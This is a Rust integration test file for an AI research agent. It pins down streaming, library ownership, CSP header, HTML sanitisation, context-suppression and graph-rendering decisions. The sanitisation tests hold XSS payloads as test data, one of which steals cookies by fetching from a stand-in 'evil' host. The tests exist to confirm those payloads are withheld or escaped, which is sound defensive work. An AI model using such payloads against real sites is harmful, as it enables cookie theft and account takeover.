//! Integration coverage for the pure research-loop decisions (T1203–T1208).
//!
//! The behaviours are ported from `routes/research/research_routes.py`,
//! `core/middleware.py`, `src/visual_report.py`, `routes/chat_helpers.py` and
//! `static/js/researchSynapse.js`. Every assertion pins a decision that the
//! owning layer applies; none of them touches a clock, a channel, a database,
//! the network or a model. The security cases are written so that including a
//! memory source, emitting an unsanitized fragment, relaxing `CSP` outside the
//! report branch, or choosing the removed poll makes a test fail.

use odysseus_agent::research_loop::{
    AccessDecision, ArchiveState, BroadcastDecision, ContentProvenance, ContextPolicy,
    ContextSources, CspDecision, CspRelaxation, CspRoute, EdgeState, FragmentDecision, GraphState,
    Inclusion, InlineScriptPolicy, JobState, LEGACY_POLL_INTERVAL_MS, LibraryAction,
    LibraryDecision, LibraryEntry, LibraryExclusion, LibrarySort, MAX_LEAVES_PER_UPDATE,
    MAX_SUB_NODES, PDF_PREVIEW_CSP, PollDelivery, ProgressSnapshot, ProgressSource, REPORT_CSP,
    REPORT_EXTRA_TAGS, REPORT_IMAGE_ATTRS, REPORT_LINK_ATTRS, RagRequest, ResearchPhase,
    SPINOFF_MARKER, SanitizationPass, SessionMessage, SessionRole, StreamPolicy, SynapseGraph,
    SynapseNodeKind, app_shell_csp, broadcast_decision, concise_label, context_policy,
    context_sources, csp_decision, csp_route, escape_html, fragment_decision, is_research_spinoff,
    library_visibility, library_write_decision, owner_decision, phase_label, sort_library,
    stream_policy,
};

// ─── T1203 — poll forbidden, broadcast is the only stream source ─────────

/// Exhaustive match: adding a second `ProgressSource` variant breaks this test.
fn source_is_permitted(source: ProgressSource) -> bool {
    match source {
        ProgressSource::Broadcast => true,
    }
}

/// Exhaustive match: adding an allowed poll variant breaks this test.
fn poll_is_forbidden(poll: PollDelivery) -> bool {
    match poll {
        PollDelivery::Forbidden => true,
    }
}

#[test]
fn stream_policy_is_broadcast_only() {
    let policy: StreamPolicy = stream_policy();
    assert_eq!(policy.source, ProgressSource::Broadcast);
    assert_eq!(policy.poll, PollDelivery::Forbidden);
    assert_eq!(LEGACY_POLL_INTERVAL_MS, 1_500);
    assert!(source_is_permitted(policy.source));
    assert!(poll_is_forbidden(policy.poll));
}

#[test]
fn broadcast_deduplicates_progress_and_always_emits_terminal() {
    let first = ProgressSnapshot {
        phase: String::from("searching"),
        round: 1,
        sources: 3,
    };
    let same = ProgressSnapshot {
        phase: String::from("searching"),
        round: 1,
        sources: 3,
    };
    let changed = ProgressSnapshot {
        phase: String::from("reading"),
        round: 2,
        sources: 7,
    };
    assert_eq!(
        broadcast_decision(None, JobState::Running, &first),
        BroadcastDecision::Publish
    );
    assert_eq!(
        broadcast_decision(Some(&first), JobState::Running, &same),
        BroadcastDecision::Suppressed
    );
    assert_eq!(
        broadcast_decision(Some(&first), JobState::Running, &changed),
        BroadcastDecision::Publish
    );
    for terminal in [JobState::Done, JobState::Error] {
        assert_eq!(
            broadcast_decision(Some(&first), terminal, &same),
            BroadcastDecision::Final
        );
    }
}

// ─── T1204 — library, detail, archive, delete and image hiding ───────────

fn entry(
    id: &str,
    owner: Option<&str>,
    query: &str,
    archive: ArchiveState,
    completed_at: u64,
    source_count: usize,
) -> LibraryEntry {
    LibraryEntry {
        id: String::from(id),
        owner: owner.map(String::from),
        query: String::from(query),
        archive,
        completed_at,
        source_count,
    }
}

fn ids(entries: &[LibraryEntry]) -> Vec<&str> {
    entries.iter().map(|item| item.id.as_str()).collect()
}

#[test]
fn library_view_filters_owner_archive_and_search_exactly() {
    let live = entry(
        "a",
        Some("alice"),
        "Quantum Computing",
        ArchiveState::Active,
        200,
        4,
    );
    let archived = entry(
        "b",
        Some("alice"),
        "Archived quantum",
        ArchiveState::Archived,
        300,
        1,
    );
    let foreign = entry(
        "c",
        Some("bob"),
        "Quantum by bob",
        ArchiveState::Active,
        400,
        9,
    );
    let legacy = entry("d", None, "Legacy quantum", ArchiveState::Active, 500, 2);

    assert_eq!(
        library_visibility(&live, "alice", ArchiveState::Active, None),
        Ok(())
    );
    assert_eq!(
        library_visibility(&live, "alice", ArchiveState::Active, Some("QUANTUM")),
        Ok(())
    );
    assert_eq!(
        library_visibility(&archived, "alice", ArchiveState::Archived, None),
        Ok(())
    );
    assert_eq!(
        library_visibility(&live, "alice", ArchiveState::Archived, None),
        Err(LibraryExclusion::WrongArchiveState)
    );
    assert_eq!(
        library_visibility(&live, "alice", ArchiveState::Active, Some("relativity")),
        Err(LibraryExclusion::SearchMiss)
    );
    assert_eq!(
        library_visibility(&foreign, "alice", ArchiveState::Active, None),
        Err(LibraryExclusion::ForeignOwner)
    );
    assert_eq!(
        library_visibility(&legacy, "alice", ArchiveState::Active, None),
        Err(LibraryExclusion::ForeignOwner)
    );
    assert_eq!(
        library_visibility(&live, "", ArchiveState::Active, None),
        Err(LibraryExclusion::ForeignOwner)
    );
}

#[test]
fn library_sort_orders_are_exact_and_deterministic() {
    let mut entries = vec![
        entry("a", Some("u"), "Zebra", ArchiveState::Active, 100, 9),
        entry("b", Some("u"), "apple pie", ArchiveState::Active, 200, 5),
        entry("c", Some("u"), "Banana", ArchiveState::Active, 300, 5),
    ];

    sort_library(&mut entries, LibrarySort::Recent);
    assert_eq!(ids(&entries), ["c", "b", "a"]);
    sort_library(&mut entries, LibrarySort::Oldest);
    assert_eq!(ids(&entries), ["a", "b", "c"]);
    sort_library(&mut entries, LibrarySort::MostSources);
    assert_eq!(ids(&entries), ["a", "b", "c"]);
    sort_library(&mut entries, LibrarySort::Alpha);
    assert_eq!(ids(&entries), ["b", "c", "a"]);
}

#[test]
fn ownership_gate_returns_not_found_never_forbidden() {
    assert_eq!(
        owner_decision("alice", Some("alice")),
        AccessDecision::Allowed
    );
    assert_eq!(
        owner_decision("bob", Some("alice")),
        AccessDecision::NotFound
    );
    assert_eq!(owner_decision("alice", None), AccessDecision::NotFound);
    assert_eq!(owner_decision("", Some("")), AccessDecision::NotFound);
}

#[test]
fn library_writes_pin_archive_delete_and_image_hide_actions() {
    let archive = LibraryAction::Archive(ArchiveState::Archived);
    assert_eq!(
        library_write_decision("alice", Some("alice"), archive.clone()),
        LibraryDecision::Apply(archive.clone())
    );
    assert_eq!(
        library_write_decision("alice", Some("alice"), LibraryAction::Delete),
        LibraryDecision::Apply(LibraryAction::Delete)
    );
    let hide = LibraryAction::HideImage(String::from("https://example.com/x.png"));
    assert_eq!(
        library_write_decision("alice", Some("alice"), hide.clone()),
        LibraryDecision::Apply(hide)
    );
    assert_eq!(
        library_write_decision("alice", Some("alice"), LibraryAction::UnhideAllImages),
        LibraryDecision::Apply(LibraryAction::UnhideAllImages)
    );

    let compound = LibraryAction::ArchiveAndHideImage {
        state: ArchiveState::Active,
        url: String::from("https://example.com/bad.png"),
    };
    assert_eq!(
        library_write_decision("alice", Some("alice"), compound.clone()),
        LibraryDecision::Apply(compound)
    );

    for owner in [None, Some("bob")] {
        assert_eq!(
            library_write_decision("alice", owner, LibraryAction::Delete),
            LibraryDecision::NotFound
        );
        assert_eq!(
            library_write_decision("alice", owner, archive.clone()),
            LibraryDecision::NotFound
        );
        assert_eq!(
            library_write_decision("alice", owner, LibraryAction::HideImage(String::new())),
            LibraryDecision::NotFound
        );
        assert_eq!(
            library_write_decision("alice", owner, LibraryAction::UnhideAllImages),
            LibraryDecision::NotFound
        );
    }
}

// ─── T1205 — the relaxed CSP is a narrow report-only branch ──────────────

#[test]
fn relaxed_csp_is_selected_only_for_standalone_reports() {
    assert_eq!(
        csp_route("/api/research/report/rp-123"),
        CspRoute::ResearchReport
    );
    for path in [
        "/api/research/report",
        "/api/research/library",
        "/api/research/reports/rp-123",
        "/api/research/reporting",
        "/",
    ] {
        assert_eq!(csp_route(path), CspRoute::AppShell, "{path}");
    }

    let report: CspDecision = csp_decision(csp_route("/api/research/report/rp-123"));
    assert_eq!(report.route, CspRoute::ResearchReport);
    assert_eq!(report.scripts, InlineScriptPolicy::UnsafeInline);
    assert_eq!(report.relaxation, CspRelaxation::ReportOnly);

    for route in [
        CspRoute::AppShell,
        CspRoute::ToolRender,
        CspRoute::DocumentPdfPreview,
    ] {
        let decision = csp_decision(route);
        assert_ne!(decision.scripts, InlineScriptPolicy::UnsafeInline);
        assert_eq!(decision.relaxation, CspRelaxation::None);
    }
    assert_eq!(
        csp_decision(CspRoute::ToolRender).scripts,
        InlineScriptPolicy::HeaderOmitted
    );
    assert_eq!(
        csp_decision(CspRoute::DocumentPdfPreview).scripts,
        InlineScriptPolicy::NoSources
    );
    assert_eq!(
        csp_decision(CspRoute::AppShell).scripts,
        InlineScriptPolicy::NonceOnly
    );
}

/// T4467: this crate owns the two CSP header strings. `document_more.rs`
/// mirrors them because services cannot depend on agent without a new Cargo
/// edge, so the mirror is pinned by value here rather than by a re-export.
#[test]
fn the_services_csp_mirror_is_byte_identical_to_the_owner() {
    let mirror = include_str!("../../services/src/document_more.rs");
    assert!(
        mirror.contains(REPORT_CSP),
        "document_more.rs drifted from the agent-owned REPORT_CSP"
    );
    assert!(
        mirror.contains(PDF_PREVIEW_CSP),
        "document_more.rs drifted from the agent-owned PDF_PREVIEW_CSP"
    );
}

#[test]
fn csp_headers_pin_the_report_relaxation_and_default_hardening() {
    assert_eq!(
        REPORT_CSP,
        "default-src 'self'; script-src 'self' 'unsafe-inline'; \
         style-src 'self' 'unsafe-inline'; font-src 'self'; \
         img-src 'self' data: blob: https:; connect-src 'self'; frame-ancestors 'none'"
    );
    assert!(REPORT_CSP.contains("script-src 'self' 'unsafe-inline'"));
    assert!(!REPORT_CSP.contains("nonce-"));
    assert!(REPORT_CSP.contains("img-src 'self' data: blob: https:"));
    assert!(REPORT_CSP.contains("frame-ancestors 'none'"));
    assert_eq!(
        PDF_PREVIEW_CSP,
        "default-src 'none'; frame-ancestors 'self'"
    );

    let shell = app_shell_csp("nonce-abc");
    assert!(shell.contains("script-src 'self' 'nonce-nonce-abc'"));
    assert!(!shell.contains("script-src 'self' 'unsafe-inline'"));
    assert!(shell.contains("frame-ancestors 'none'"));
    assert_ne!(app_shell_csp("a"), app_shell_csp("b"));
}

// ─── T1206 — crawled content is untrusted until sanitised ────────────────

#[test]
fn untrusted_fragments_are_withheld_until_the_allowlist_pass() {
    for payload in [
        "<script>alert(document.domain)</script>",
        "<img src=x onerror=\"fetch('//evil/'+document.cookie)\">",
        "<a href=\"javascript:alert(1)\">x</a>",
    ] {
        for provenance in [ContentProvenance::CrawledPage, ContentProvenance::LlmReport] {
            let fragment = odysseus_agent::research_loop::ReportFragment {
                html: payload,
                provenance,
                pass: SanitizationPass::Pending,
            };
            assert_eq!(fragment_decision(&fragment), FragmentDecision::Withhold);
        }
    }

    let clean = odysseus_agent::research_loop::ReportFragment {
        html: "<p>body</p>",
        provenance: ContentProvenance::CrawledPage,
        pass: SanitizationPass::Clean,
    };
    assert_eq!(
        fragment_decision(&clean),
        FragmentDecision::Emit("<p>body</p>")
    );

    let template = odysseus_agent::research_loop::ReportFragment {
        html: "<div class=\"hero\"></div>",
        provenance: ContentProvenance::Template,
        pass: SanitizationPass::Pending,
    };
    assert_eq!(
        fragment_decision(&template),
        FragmentDecision::Emit("<div class=\"hero\"></div>")
    );
    assert!(!ContentProvenance::CrawledPage.is_trusted());
    assert!(!ContentProvenance::LlmReport.is_trusted());
    assert!(ContentProvenance::Template.is_trusted());
}

#[test]
fn request_supplied_template_fields_are_escaped() {
    let category = "\"><script>alert(document.domain)</script>";
    let escaped = escape_html(category);
    assert_eq!(
        escaped,
        "&quot;&gt;&lt;script&gt;alert(document.domain)&lt;/script&gt;"
    );
    assert!(!escaped.contains("<script"));
    assert!(escaped.contains("&lt;script&gt;"));
    assert_eq!(escape_html("&\"'<>"), "&amp;&quot;&#x27;&lt;&gt;");
    assert_eq!(escape_html("plain"), "plain");
}

#[test]
fn report_allowlist_vocabulary_is_pinned() {
    assert_eq!(REPORT_EXTRA_TAGS, &["details", "summary"]);
    assert_eq!(REPORT_LINK_ATTRS, &["href", "title", "target", "rel"]);
    assert_eq!(REPORT_IMAGE_ATTRS, &["src", "alt", "title"]);
}

// ─── T1207 — spin-off suppresses both memory and RAG ─────────────────────

fn spinoff_messages() -> Vec<SessionMessage<'static>> {
    vec![SessionMessage {
        role: SessionRole::System,
        metadata_keys: &[SPINOFF_MARKER],
    }]
}

#[test]
fn spinoff_suppresses_memory_and_rag_even_when_rag_is_requested() {
    let messages = spinoff_messages();
    assert!(is_research_spinoff(&messages));
    let policy = context_policy(&messages, RagRequest::On);
    assert_eq!(policy, ContextPolicy::Spinoff);
    let sources: ContextSources = context_sources(policy);
    assert_eq!(sources.memory, Inclusion::Suppressed);
    assert_eq!(sources.rag, Inclusion::Suppressed);
    // Either inclusion would be a regression; pin both exact combinations.
    assert_ne!(
        sources,
        ContextSources {
            memory: Inclusion::Included,
            rag: Inclusion::Suppressed,
        }
    );
    assert_ne!(
        sources,
        ContextSources {
            memory: Inclusion::Suppressed,
            rag: Inclusion::Included,
        }
    );
}

#[test]
fn only_a_system_primer_marks_a_spinoff() {
    let user_marker = [SessionMessage {
        role: SessionRole::User,
        metadata_keys: &[SPINOFF_MARKER],
    }];
    assert!(!is_research_spinoff(&user_marker));
    let other_key = [SessionMessage {
        role: SessionRole::System,
        metadata_keys: &["other"],
    }];
    assert!(!is_research_spinoff(&other_key));
    let empty: [SessionMessage<'_>; 0] = [];
    assert!(!is_research_spinoff(&empty));
}

#[test]
fn ordinary_turns_honour_the_rag_request() {
    let ordinary = [SessionMessage {
        role: SessionRole::System,
        metadata_keys: &[],
    }];
    let on = context_sources(context_policy(&ordinary, RagRequest::On));
    assert_eq!(on.memory, Inclusion::Included);
    assert_eq!(on.rag, Inclusion::Included);
    let off = context_sources(context_policy(&ordinary, RagRequest::Off));
    assert_eq!(off.memory, Inclusion::Included);
    assert_eq!(off.rag, Inclusion::Suppressed);
}

// ─── T1208 — synapse graph and edge decisions ────────────────────────────

#[test]
fn synapse_rounds_add_sub_questions_from_the_root() {
    let mut graph = SynapseGraph::new();
    assert_eq!(graph.nodes().len(), 1);
    assert_eq!(graph.nodes()[0].kind, SynapseNodeKind::Root);
    assert_eq!(graph.edges(), []);

    graph.set_round(3, None);
    assert_eq!(graph.round(), 3);
    assert_eq!(graph.nodes().len(), 4);
    assert_eq!(graph.edges().len(), 3);
    let subs: Vec<_> = graph
        .nodes()
        .iter()
        .filter(|node| node.kind == SynapseNodeKind::SubQuestion)
        .collect();
    assert_eq!(subs.len(), 3);
    assert_eq!(subs[0].label.as_deref(), Some("R1"));
    assert_eq!(subs[2].label.as_deref(), Some("R3"));
    assert!(
        graph
            .edges()
            .iter()
            .all(|edge| edge.from == 0 && edge.state == EdgeState::Firing)
    );

    graph.set_round(3, None);
    graph.set_round(1, None);
    assert_eq!(graph.nodes().len(), 4);
}

#[test]
fn synapse_sources_attach_to_the_current_round() {
    let mut graph = SynapseGraph::new();
    graph.set_round(2, Some("round two"));
    graph.set_source_count(6);
    graph.set_source_count(10);
    assert_eq!(graph.sources(), 10);
    assert_eq!(graph.nodes().len(), 1 + 2 + 10);
    assert_eq!(graph.edges().len(), 2 + 10);

    let current = graph
        .nodes()
        .iter()
        .rev()
        .find(|node| node.kind == SynapseNodeKind::SubQuestion)
        .map(|node| node.id)
        .expect("two sub-questions were added");
    let attached = graph
        .edges()
        .iter()
        .filter(|edge| edge.from == current)
        .count();
    assert_eq!(attached, 10);
    let from_root = graph.edges().iter().filter(|edge| edge.from == 0).count();
    assert_eq!(from_root, 2);

    graph.set_source_count(12);
    assert_eq!(graph.edges().len(), 2 + 12);
    graph.set_source_count(12);
    assert_eq!(graph.edges().len(), 2 + 12);
}

#[test]
fn synapse_caps_freeze_and_default_are_exact() {
    let mut implicit = SynapseGraph::new();
    implicit.set_source_count(2);
    assert_eq!(
        implicit
            .nodes()
            .iter()
            .filter(|node| node.kind == SynapseNodeKind::SubQuestion)
            .count(),
        1
    );
    implicit.set_round(50, None);
    assert_eq!(
        implicit
            .nodes()
            .iter()
            .filter(|node| node.kind == SynapseNodeKind::SubQuestion)
            .count(),
        MAX_SUB_NODES
    );
    assert_eq!(implicit.edges().len(), MAX_SUB_NODES + 2);

    let mut graph = SynapseGraph::new();
    graph.set_round(1, None);
    graph.set_source_count(20);
    assert_eq!(graph.edges().len(), 1 + MAX_LEAVES_PER_UPDATE);
    assert_eq!(graph.sources(), 20);
    graph.settle();
    assert!(
        graph
            .edges()
            .iter()
            .all(|edge| edge.state == EdgeState::Settled)
    );
    graph.freeze();
    assert_eq!(graph.state(), GraphState::Frozen);
    graph.set_round(2, None);
    graph.set_source_count(99);
    assert_eq!(graph.nodes().len(), 1 + 1 + MAX_LEAVES_PER_UPDATE);

    let default_graph = SynapseGraph::default();
    assert_eq!(default_graph.nodes().len(), 1);
    assert_eq!(default_graph.state(), GraphState::Live);
}

#[test]
fn synapse_phase_labels_and_labels_are_exact() {
    assert_eq!(phase_label(ResearchPhase::Probing), "verifying model");
    assert_eq!(phase_label(ResearchPhase::Planning), "planning strategy");
    assert_eq!(phase_label(ResearchPhase::Searching), "searching");
    assert_eq!(phase_label(ResearchPhase::Reading), "reading sources");
    assert_eq!(phase_label(ResearchPhase::Analyzing), "analyzing findings");
    assert_eq!(phase_label(ResearchPhase::Writing), "writing report");
    assert_eq!(phase_label(ResearchPhase::Error), "error");
    assert_eq!(phase_label(ResearchPhase::Done), "complete");
    assert_eq!(concise_label("  a   b  ", 10), "a b");
    assert_eq!(concise_label("abcdefghij", 5), "abcd…");
    assert_eq!(concise_label("abc", 3), "abc");
}

// Keep the type in the public surface pinned even where a test only checks a
// decision that contains it.
#[test]
fn a_clean_fragment_never_changes_as_str() {
    let fragment = odysseus_agent::research_loop::ReportFragment {
        html: "<b>kept</b>",
        provenance: ContentProvenance::LlmReport,
        pass: SanitizationPass::Clean,
    };
    let copy = fragment.clone();
    assert_eq!(fragment_decision(&fragment), fragment_decision(&copy));
    assert_eq!(fragment, copy);
}
